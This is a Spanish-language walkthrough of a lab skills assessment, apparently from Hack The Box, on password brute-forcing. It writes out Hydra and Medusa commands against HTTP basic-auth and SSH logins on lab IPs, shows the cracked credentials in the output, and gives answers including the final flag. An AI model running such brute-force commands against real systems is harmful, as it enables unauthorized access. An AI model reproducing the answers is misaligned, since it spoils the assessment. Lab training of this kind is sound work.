La primera parte de la evaluación de habilidades requerirá que hagas fuerza bruta contra la instancia objetivo. Encontrar exitosamente el login correcto te proporcionará el nombre de usuario necesario para comenzar la **Skills Assessment Part 2**.

Las siguientes wordlists pueden ser útiles durante este ejercicio:
[usernames.txt](https://github.com/danielmiessler/SecLists/blob/master/Usernames/top-usernames-shortlist.txt) y
[passwords.txt](https://github.com/danielmiessler/SecLists/blob/master/Passwords/Common-Credentials/2023-200_most_used_passwords.txt)

### Comando Hydra:

```java
hydra -L /usr/share/wordlists/seclists/Usernames/top-usernames-shortlist.txt \
-P /usr/share/wordlists/2023-200_most_used_passwords.txt \
83.136.250.108 http-get / -s 42774
```

```css
Hydra v9.4 (c) 2022 by van Hauser/THC & David Maciejak - Please do not use in military or secret service organizations, or for illegal purposes (this is non-binding, these *** ignore laws and ethics anyway).

Hydra (https://github.com/vanhauser-thc/thc-hydra) starting at 2026-01-04 17:21:49
[DATA] max 16 tasks per 1 server, overall 16 tasks, 3400 login tries (l:17/p:200), ~213 tries per task
[DATA] attacking http-get://83.136.250.108:42774/
[42774][http-get] host: 83.136.250.108   login: admin   password: Admin123
[STATUS] 1315.00 tries/min, 1315 tries in 00:01h, 2085 to do in 00:02h, 16 active
```

---

### Preguntas

**1. ¿Cuál es la contraseña para el login de autenticación básica?**

> Admin123

**2. Después de hacer fuerza bruta exitosamente al login, ¿cuál es el nombre de usuario que se te proporciona para la siguiente parte de la evaluación de habilidades?**

> satwossh

---

## Skills Assessment Part 2

Esta es la segunda parte de la evaluación de habilidades.
`DEBES COMPLETAR LA PRIMERA PARTE ANTES DE COMENZAR ESTA`.

Usa el nombre de usuario proporcionado tras completar la Parte 1 para hacer fuerza bruta al login en la instancia objetivo.

### Medusa

```ruby
medusa -h 83.136.253.132 -n 56052 -u satwossh \
-P /usr/share/wordlists/2023-200_most_used_passwords.txt \
-M ssh -t 6
```

```text
ACCOUNT FOUND: [ssh] Host: 83.136.253.132 User: satwossh Password: password1 [SUCCESS]
```

---

### Preguntas

**1. ¿Cuál es el nombre de usuario del usuario FTP que encuentras mediante fuerza bruta?**

> thomas

**2. ¿Cuál es la flag contenida en `flag.txt`?**

> HTB{brut3f0rc1ng_succ3ssful}

